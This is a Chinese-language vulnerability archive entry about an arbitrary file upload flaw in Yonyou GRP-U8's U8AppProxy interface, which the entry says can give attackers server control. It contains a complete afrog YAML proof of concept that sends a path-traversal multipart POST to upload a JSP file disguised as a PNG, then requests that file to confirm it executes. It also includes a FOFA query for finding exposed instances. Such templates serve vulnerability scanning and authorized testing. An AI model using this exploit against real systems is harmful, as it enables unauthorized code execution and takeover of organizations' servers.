---
title: 'yonyou-grp-u8-app-proxy-uploadfile: 用友 GRP-U8 U8AppProxy 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-app-proxy-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/8ni7HU9EKs_oiU42Xp3tb9jrvbDP1EpFhSheeWEdlaekgY1tWK3F7y_jgTy_rIHSAv8RSW8zGdcnS53WEOPMx9ke8er8xuu8QrFU9IPjzRhnmQVqCTAvZzMrsabODlvpNd1nkgkxHA
references:
- https://huaweicloud.csdn.net/6715bda50636ea24a0c1c78a.html
- https://cn-sec.com/archives/1859527.html
- https://github.com/fliggyaa/fscanpoc
- https://github.com/novysodope/fupo_for_yonyou
- https://zhuanlan.zhihu.com/p/612855739
- https://cn-sec.com/archives/1878574.html
---

# yonyou-grp-u8-app-proxy-uploadfile: 用友 GRP-U8 U8AppProxy 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8ni7HU9EKs_oiU42Xp3tb9jrvbDP1EpFhSheeWEdlaekgY1tWK3F7y_jgTy_rIHSAv8RSW8zGdcnS53WEOPMx9ke8er8xuu8QrFU9IPjzRhnmQVqCTAvZzMrsabODlvpNd1nkgkxHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 GRP-U8 U8AppProxy接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。fofa: title="用友GRP-U8行政事业内控管理软件"

## PoC

```yaml
id: yonyou-grp-u8-app-proxy-uploadfile

info:
  name: 用友 GRP-U8 U8AppProxy 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |
    用友 GRP-U8 U8AppProxy接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa: title="用友GRP-U8行政事业内控管理软件"
  reference:
    - https://mp.weixin.qq.com/s/vrfBOj62Wq54of4rcY-pIQ

set:
  randstr: randomLowercase(5)
  randbody: randomLowercase(28)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /U8AppProxy?gnid=myinfo&id=saveheader&zydm=../../{{randstr}}
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"1.jsp\"\r\n\
        Content-Type: image/png\r\n\
        \r\n\
        <% out.println(\"{{randbody}}\");%>\r\n\
        --WebKitFormBoundary{{rboundary}}-\r\n\
        "
    expression: response.status == 500
  r1:
    request:
      method: GET
      path: /{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-app-proxy-uploadfile-用友-grp-u8-u8appproxy-任意文件上传.yaml`](../../pocs/2025/2025_yonyou-grp-u8-app-proxy-uploadfile-用友-grp-u8-u8appproxy-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-app-proxy-uploadfile.yaml
- https://huaweicloud.csdn.net/6715bda50636ea24a0c1c78a.html
- https://cn-sec.com/archives/1859527.html
- https://github.com/fliggyaa/fscanpoc
- https://github.com/novysodope/fupo_for_yonyou
- https://zhuanlan.zhihu.com/p/612855739
- https://cn-sec.com/archives/1878574.html
